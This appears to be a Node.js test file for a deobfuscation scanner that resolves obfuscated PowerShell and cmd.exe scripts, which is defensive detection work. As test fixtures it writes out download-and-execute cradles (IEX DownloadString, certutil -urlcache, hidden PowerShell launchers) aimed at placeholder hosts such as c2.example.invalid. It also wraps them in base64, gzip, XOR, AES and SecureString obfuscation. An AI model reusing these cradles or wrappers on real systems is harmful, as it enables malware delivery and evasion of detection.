'use strict';
// ps-eval.test.js — the PowerShell evaluator (src/decoders/ps-obfuscation.js)
// and the cmd.exe reader (src/decoders/cmd-eval.js): what they resolve,
// what they leave as written, when they make a finding, and that hostile
// scripts stay inside the per-file budget (script-eval.js).

const test = require('node:test');
const assert = require('node:assert/strict');
const zlib = require('node:zlib');
const crypto = require('node:crypto');

const D = require('../../scripts/misc/deobf_depth.js');
const { PS: HOSTILE_PS, CMD: HOSTILE_CMD, SCAN: HOSTILE_SCAN } = require('../helpers/hostile-scripts.js');

const L = D.loadLoupe({});
const Det = L.EncodedContentDetector;
const SE = L.ScriptEval;

function ps(text) {
  const d = new Det();
  d._ownScriptEvalBudget = SE.makeBudget();
  const c = d._findPowerShellObfuscationCandidates(text, { formatTag: 'ps1' });
  return c[0] || null;
}
function cmd(text, tag) {
  const d = new Det();
  d._ownScriptEvalBudget = SE.makeBudget();
  const c = d._findCmdEvalCandidates(text, { formatTag: tag || 'bat' });
  return c[0] || null;
}
async function scan(text, formatTag) {
  const d = new Det();
  return d.scan(text, new TextEncoder().encode(text), { fileType: '', formatTag });
}
const evalFindings = (list) => (list || []).filter(f => f && /^(?:PowerShell|cmd\.exe) deobfuscation$/.test(f.encoding));
const layerTexts = (c) => {
  const out = [];
  const walk = (ls) => { for (const l of ls || []) { out.push(l.text || l.code); walk(l.layers); } };
  walk(c.layers);
  return out;
};
const allText = (c) => [c.deobfuscated].concat(layerTexts(c)).join('\n');

const PAYLOAD = "IEX (New-Object Net.WebClient).DownloadString('http://update.example.invalid/stage2.ps1')";
const q = (s) => "'" + s.replace(/'/g, "''") + "'";

// ── PowerShell: what resolves ──────────────────────────────────────────────

test('PowerShell: -f reorder, -join of [char] codes, -replace junk, reversal, ticks and case fold to literals', () => {
  const src = [
    '$a = "{2}{0}{1}" -f \'ple.inv\',\'alid\',\'http://update.exam\'',
    "$b = -join [char[]](47,115,116,97,103,101)",
    "$c = '2#.p#s1' -replace '#', ''",
    "$d = -join ('tneilCbeW.teN'[-1..-13])",
    '$w = N`Ew-oB`JeCt $d',
    '$w.DownloadString($a + $b + $c)',
  ].join('\n');
  const c = ps(src);
  assert.ok(c, 'a candidate');
  const t = c.deobfuscated;
  assert.match(t, /^\$a = 'http:\/\/update\.example\.invalid'$/m);
  assert.match(t, /^\$b = '\/stage'$/m);
  assert.match(t, /^\$c = '2\.ps1'$/m);
  assert.match(t, /^\$d = 'Net\.WebClient'$/m);
  assert.match(t, /^\$w = New-Object \$d$/im);
  assert.match(t, /DownloadString\('http:\/\/update\.example\.invalid\/stage2\.ps1'\)/);
});

test('PowerShell: the invocation operators on built names, and the names obfuscators index into', () => {
  const lines = [
    "&('i'+'ex') " + q(PAYLOAD),
    ".($ShellId[1]+$ShellId[13]+'x') " + q(PAYLOAD),
    ".($PSHome[4]+$PSHome[30]+'x') " + q(PAYLOAD),
    "& ($env:ComSpec[4,15,25] -join '') " + q(PAYLOAD),
    "&((Get-Variable '*mdr*').Name[3,11,2] -join '') " + q(PAYLOAD),
    ".($VerbosePreference.ToString()[1,3]+'x' -join '') " + q(PAYLOAD),
    "&(gcm *ke-*pr*) " + q(PAYLOAD),
  ];
  for (const l of lines) {
    const c = ps(l);
    assert.ok(c, l);
    assert.equal(c.layers.length, 1, l);
    assert.equal(c.layers[0].kind, 'Invoke-Expression', l);
    assert.equal(c.layers[0].code, PAYLOAD, l);
    assert.match(c.deobfuscated, /^# Invoke-Expression runs this code \(decoded by Loupe\):\n/, l);
  }
});

test('PowerShell: an Invoke-Expression onion, each layer a layer of the finding', async () => {
  const l2 = 'iex (-join ' + q(Array.from(PAYLOAD).reverse().join('')) + '[-1..-' + PAYLOAD.length + '])';
  const l1 = '$x = [Convert]::FromBase64String(' + q(Buffer.from(l2).toString('base64')) + ')\niex ([Text.Encoding]::UTF8.GetString($x))';
  const src = 'powershell -nop -enc ' + Buffer.from(l1, 'utf16le').toString('base64');
  const f = evalFindings(await scan('$p = ' + q(src) + '\n& ([scriptblock]::Create($p))', 'ps1'));
  assert.ok(f.length >= 1);
  const texts = [];
  const walk = (list) => { for (const x of list || []) { if (x._deobfuscatedText) texts.push(x._deobfuscatedText); walk(x.innerFindings); } };
  walk(f);
  assert.ok(texts.some(t => t.trim() === PAYLOAD), 'the innermost layer is the payload');
  assert.ok(f[0].iocs.some(i => i.url === 'http://update.example.invalid/stage2.ps1'));
  assert.ok(['high', 'critical'].includes(f[0].severity));
});

test('PowerShell: deflate and gzip stages, -bxor with a byte and a key, AES, SecureString with a key', () => {
  const deflate = "IEX (New-Object IO.StreamReader((New-Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String('" + zlib.deflateRawSync(Buffer.from(PAYLOAD)).toString('base64') + "'),[IO.Compression.CompressionMode]::Decompress)),[Text.Encoding]::ASCII)).ReadToEnd()";
  const gzip = "$s = New-Object IO.MemoryStream(,[Convert]::FromBase64String('" + zlib.gzipSync(Buffer.from(PAYLOAD)).toString('base64') + "'))\n$g = New-Object IO.Compression.GzipStream($s, [IO.Compression.CompressionMode]::Decompress)\n$m = New-Object IO.MemoryStream\n$g.CopyTo($m)\niex ([Text.Encoding]::UTF8.GetString($m.ToArray()))";
  const xor1 = "$b = [Convert]::FromBase64String('" + Buffer.from(Buffer.from(PAYLOAD).map(x => x ^ 0x5A)).toString('base64') + "')\n$o = foreach ($x in $b) { $x -bxor 0x5A }\niex ([Text.Encoding]::ASCII.GetString([byte[]]$o))";
  const key = Buffer.from('L0up3');
  const xorK = "$k = [Text.Encoding]::ASCII.GetBytes('L0up3')\n$b = [Convert]::FromBase64String('" + Buffer.from(Buffer.from(PAYLOAD).map((x, i) => x ^ key[i % 5])).toString('base64') + "')\nfor ($i = 0; $i -lt $b.Length; $i++) { $b[$i] = $b[$i] -bxor $k[$i % $k.Length] }\niex ([Text.Encoding]::ASCII.GetString($b))";
  const aesKey = crypto.randomBytes(32), iv = crypto.randomBytes(16);
  const ci = crypto.createCipheriv('aes-256-cbc', aesKey, iv);
  const enc = Buffer.concat([ci.update(Buffer.from(PAYLOAD, 'utf16le')), ci.final()]);
  const aes = "$a = [Security.Cryptography.Aes]::Create()\n$a.Key = [Convert]::FromBase64String('" + aesKey.toString('base64') + "')\n$a.IV = [Convert]::FromBase64String('" + iv.toString('base64') + "')\n$c = [Convert]::FromBase64String('" + enc.toString('base64') + "')\niex ([Text.Encoding]::Unicode.GetString($a.CreateDecryptor().TransformFinalBlock($c, 0, $c.Length)))";
  // ConvertFrom-SecureString's format with a key: AES-CBC of UTF-16.
  const ssKey = Buffer.from(Array.from({ length: 32 }, (_, i) => 100 + i));
  const ssIv = crypto.randomBytes(16);
  const sc = crypto.createCipheriv('aes-256-cbc', ssKey, ssIv);
  const ct = Buffer.concat([sc.update(Buffer.from(PAYLOAD, 'utf16le')), sc.final()]);
  const blob = '76492d1116743f0423413b16050a5345' + Buffer.from('2|' + ssIv.toString('base64') + '|' + ct.toString('hex'), 'utf16le').toString('base64');
  const ss = "iex ([Runtime.InteropServices.Marshal]::PtrToStringAuto([Runtime.InteropServices.Marshal]::SecureStringToBSTR(('" + blob + "' | ConvertTo-SecureString -Key (100..131)))))";
  for (const [name, src] of Object.entries({ deflate, gzip, xor1, xorK, aes, ss })) {
    const c = ps(src);
    assert.ok(c, name);
    assert.ok(layerTexts(c).includes(PAYLOAD), name + ': ' + JSON.stringify(layerTexts(c)).slice(0, 300));
  }
});

test('PowerShell: a variable the script has not set yet is $null; one it never sets is unknown', () => {
  // RC4-style: $J is used before it is set.
  const c = ps("$s = 0..3; 0..3 | % { $J = ($J + $s[$_]) % 4 }; $r = 'v' + $J\niex $r");
  assert.equal(c.layers[0].code, 'v2');
  const u = ps("$u = 'cmd' + $Unset\niex $u");
  assert.ok(!u || !u.layers.length, 'an unknown variable makes the code unknown');
});

test('PowerShell: what a cmdlet or a method may have set is not known', () => {
  for (const src of [
    "$r = 'a'; Invoke-WebRequest 'http://x.example.invalid' -OutVariable r | Out-Null; iex $r",
    "$x = 0; $null = [int]::TryParse('5', [ref]$x); iex ('v' + $x)",
    "$h = @{ a = 'i'; b = 'e'; c = 'x' }; iex (-join $h.Values)",
    "if ((Get-Random) -gt 5) { function f { 'iex' } }; iex (f)",
    ". .\\lib.ps1; iex ('v' + $later); $later = 1",
  ]) {
    const c = ps(src);
    assert.ok(!c || !c.layers.length, src + ' → ' + (c && JSON.stringify(c.layers)));
  }
});

test('PowerShell: what cannot be known stays as the script wrote it', () => {
  const c = ps("$p = \"$env:TEMP\\\" + ('a' + '.exe')\nInvoke-WebRequest -Uri ('ht' + 'tps://cdn.example.invalid/a.exe') -OutFile $p\nStart-Process $p");
  assert.match(c.deobfuscated, /\$p = "\$env:TEMP\\" \+ 'a\.exe'/);
  assert.match(c.deobfuscated, /-Uri '?https:\/\/cdn\.example\.invalid\/a\.exe'? /);
  assert.ok(!/⟨/.test(c.deobfuscated));
});

test('PowerShell: .NET regular expressions are translated only where they read the same', () => {
  const run = (src) => { const c = ps(src + "\niex $r"); return c && c.layers[0] ? c.layers[0].code : null; };
  assert.equal(run("$r = 'aXbXc' -creplace 'X', ''"), 'abc');
  assert.equal(run("$r = 'a1b22c' -replace '(\\d+)', '<$1>'"), 'a<1>b<22>c');
  assert.equal(run("$r = -join ('cba' -split '' | Sort-Object)"), null, 'Sort-Object is not evaluated');
  assert.equal(run("$r = -join [regex]::Matches('olleh', '.', 'RightToLeft')"), 'hello');
  assert.equal(run("$r = ('a.b.c' -split '\\.', 2) -join '|'"), 'a|b.c');
  // Refused: a back-reference, look-around, a named group.
  assert.equal(run("$r = 'aa' -replace '(a)\\1', 'b'"), null);
  assert.equal(run("$r = 'ab' -replace 'a(?=b)', 'x'"), null);
  assert.equal(run("$r = 'ab' -replace '(?<n>a)', 'x'"), null);
});

test('PowerShell: ordinary module code is not a finding', async () => {
  const benign = [
    'function Get-Thing {',
    '  param([string]$Name, [int]$Count = 2)',
    '  $parts = @()',
    '  for ($i = 0; $i -lt $Count; $i++) { $parts += "{0}-{1}" -f $Name, $i }',
    "  $joined = $parts -join ','",
    "  $cmd = 'Get-Item -Path {0}' -f $joined",
    '  Invoke-Expression $cmd',
    '  $url = "https://api.example.com/v1/" + $Name',
    '  Invoke-RestMethod -Uri $url',
    '}',
    "Write-Host ('Done: {0}' -f (Get-Date))",
  ].join('\n');
  assert.equal(evalFindings(await scan(benign, 'ps1')).length, 0);
});

// ── cmd.exe ────────────────────────────────────────────────────────────────

test('cmd.exe: carets, quotes, set chains, substrings, delayed expansion, for /f', () => {
  const c = cmd([
    '@echo off',
    'setlocal EnableDelayedExpansion',
    'set a=ce^rt',
    'set "b=ut""il"',
    'set c=%COMSPEC:~-7,1%',
    'set d=!a!!b!',
    'for /f "tokens=*" %%x in (\'echo -urlcache\') do c^al^l !d! %%x -split -f http://files.example.invalid/a.exe a.exe',
  ].join('\n'));
  assert.ok(c);
  assert.match(c.deobfuscated, /certutil -urlcache -split -f http:\/\/files\.example\.invalid\/a\.exe a\.exe/);
});

test('cmd.exe: a line echoed into cmd, the for /l reversal and the three characters !V! leaves', () => {
  const rev = 'certutil -urlcache -f http://files.example.invalid/b.exe b.exe';
  const line = 'cmd /V:ON /C "set X=' + Array.from(rev).reverse().join('') + '&& for /L %i in (' + (rev.length - 1) + ',-1,0) do set V=!V!!X:~%i,1!&& if %i==0 echo !V:~3! | cmd"';
  const c = cmd(line, 'plaintext');
  assert.ok(c);
  assert.ok(allText(c).includes(rev), allText(c));
});

test('cmd.exe hands PowerShell on: an obfuscated launcher in a batch file reaches the payload', async () => {
  const inner = "iex ('{1}{0}' -f 'ad/x.ps1'')', 'IEX (New-Object Net.WebClient).DownloadString(''http://c2.example.invalid/lo')";
  const bat = '@echo off\nset p=po^wer\nset q=shell\n%p%%q% -nop -w hidden -c "' + inner + '"\n';
  const f = evalFindings(await scan(bat, 'bat'));
  assert.ok(f.length);
  const texts = [];
  const walk = (list) => { for (const x of list || []) { if (x._deobfuscatedText) texts.push(x._deobfuscatedText); walk(x.innerFindings); } };
  walk(f);
  assert.ok(texts.some(t => t.includes("DownloadString('http://c2.example.invalid/load/x.ps1')")), texts.join('\n---\n'));
});

test('cmd.exe: an ordinary batch file is not a finding', async () => {
  const bat = [
    '@echo off',
    'setlocal',
    'set ROOT=%~dp0',
    'set PY=%ROOT%python\\python.exe',
    'if not exist "%PY%" goto :nopy',
    '"%PY%" -m pip install -r "%ROOT%requirements.txt"',
    'for %%f in (*.txt) do echo %%f',
    'goto :eof',
    ':nopy',
    'echo Python not found',
  ].join('\r\n');
  assert.equal(evalFindings(await scan(bat, 'bat')).length, 0);
});

// ── Hostile scripts ────────────────────────────────────────────────────────
// Each runs through the finder with the real budget: it stops inside the
// budget's time (2 s) and the rewrite's (0.4 s), with room for a slow CI
// box, and what is counted as held never passes the memory budget.
// scripts/misc/hostile_scripts.js runs the same cases one process each and
// reports their peak memory.

function bounded(lang, src) {
  const d = new Det();
  const b = SE.makeBudget();
  d._ownScriptEvalBudget = b;
  const t0 = Date.now();
  const c = lang === 'ps' ? d._findPowerShellObfuscationCandidates(src, { formatTag: 'ps1' }) : d._findCmdEvalCandidates(src, { formatTag: 'bat' });
  return { c, b, ms: Date.now() - t0 };
}

for (const [lang, table] of [['ps', HOSTILE_PS], ['cmd', HOSTILE_CMD]]) {
  for (const [name, make] of Object.entries(table)) {
    test('hostile ' + (lang === 'ps' ? 'PowerShell' : 'cmd.exe') + ': ' + name, () => {
      const src = make();
      const { c, b, ms } = bounded(lang, src);
      assert.ok(ms < b.ms + 3000, name + ' took ' + ms + ' ms');
      assert.ok(b.mem <= b.maxMem, name + ' held ' + b.mem + ' bytes');
      for (const x of c) assert.ok(x.deobfuscated.length <= 2 * 1024 * 1024 + 4 * src.length, 'output bounded');
    });
  }
}

test('hostile, whole scan: a bomb in Base64 and a megabyte of tokens finish', async () => {
  for (const [lang, name] of [['ps', 'a gzip bomb in Base64'], ['ps', 'a deflate bomb in Base64'], ['cmd', 'a megabyte of COMSPEC substrings'], ['ps', 'a megabyte of one keyword']]) {
    const src = (lang === 'ps' ? HOSTILE_PS : HOSTILE_CMD)[name]();
    const t0 = Date.now();
    await scan(src, lang === 'ps' ? 'ps1' : 'bat');
    assert.ok(Date.now() - t0 < 8000, name + ' scan took ' + (Date.now() - t0) + ' ms');
  }
});

// The pattern decoders on the same files: each case's whole scan finishes,
// and what its findings keep (decoded text, the source pieces they quote)
// stays within the file's bounds (PARSER_LIMITS.DEOBF_*, the inflate
// total) whatever the script asks to be expanded.
for (const [name, { tag, src: make }] of Object.entries(HOSTILE_SCAN)) {
  test('hostile, whole scan: ' + name, async () => {
    const src = make();
    const t0 = Date.now();
    const f = await scan(src, tag);
    const ms = Date.now() - t0;
    assert.ok(ms < 8000, name + ' scan took ' + ms + ' ms');
    let chars = 0, bytes = 0;
    const walk = (list) => {
      for (const x of list || []) {
        for (const k of ['_deobfuscatedText', '_obfuscatedText', 'snippet']) if (typeof x[k] === 'string') chars += x[k].length;
        if (x.decodedBytes && x.decodedBytes.length) bytes += x.decodedBytes.length;
        walk(x.innerFindings);
      }
    };
    walk(f);
    const P = L.PARSER_LIMITS;
    assert.ok(chars <= 4 * P.DEOBF_KEEP_MAX + 2 * src.length, name + ' kept ' + chars + ' characters of text');
    assert.ok(bytes <= P.ENCODED_INFLATE_TOTAL + 4 * P.DEOBF_KEEP_MAX + 2 * src.length, name + ' kept ' + bytes + ' decoded bytes');
  });
}

test('the budget is per file: PowerShell and cmd.exe draw on the same one', async () => {
  const d = new Det();
  const src = 'while ($true) { $x = [char]65 }';
  const t0 = Date.now();
  await d.scan(src, new TextEncoder().encode(src), { fileType: '', formatTag: 'ps1' });
  assert.ok(Date.now() - t0 < 5000);
  const b = d._finderBudget && d._finderBudget.scriptEval;
  // The endless loop is cut short once it has run on the file's budget
  // (bar what is left for the rest of the script), or spends it.
  assert.ok(b && (b.spent || b.steps >= b.maxSteps * 0.8), 'the endless loop drew on the file\'s budget: ' + (b && b.steps));
});
